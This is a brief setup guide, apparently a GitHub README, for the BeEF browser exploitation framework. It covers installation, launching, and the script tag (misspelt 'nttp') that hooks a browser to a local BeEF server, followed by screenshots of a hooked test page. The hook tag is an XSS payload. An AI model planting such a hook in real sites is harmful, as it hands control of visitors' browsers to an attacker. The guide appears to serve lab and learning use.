![alt](url)# BeEF-XSS Setup Guide

## 🔧 Installation

### Option 1: Install via apt
```bash
sudo apt update
sudo apt install beef-xss

### Option 2: Clone from GitHub
```bash
git clone https://github.com/beefproject/beef.git
cd beef
./install

### Running BeEF
sudo beef-xss

Hooking a browser
Html
<script src="nttp://127.0.0.1:3000/hook.js"></script>


------------------------------------------------------------------
results
![main page of the website](https://github.com/user-attachments/assets/c2e8b6fd-bbfd-47db-b1f2-8abfbdd34fa1)
![hookedwebsite](https://github.com/user-attachments/assets/c8d2b78e-ec03-4075-9ca4-c7990fef8504)
<img width="1920" height="1005" alt="script" src="https://github.com/user-attachments/assets/ca4a5e84-d96d-47e6-9ae0-11c34f49f3c0" />

<img width="1920" height="1005" alt="run beef-xss" src="https://github.com/user-attachments/assets/ec1703f7-dcb9-4757-98b8-49e8ee7b0da0" />
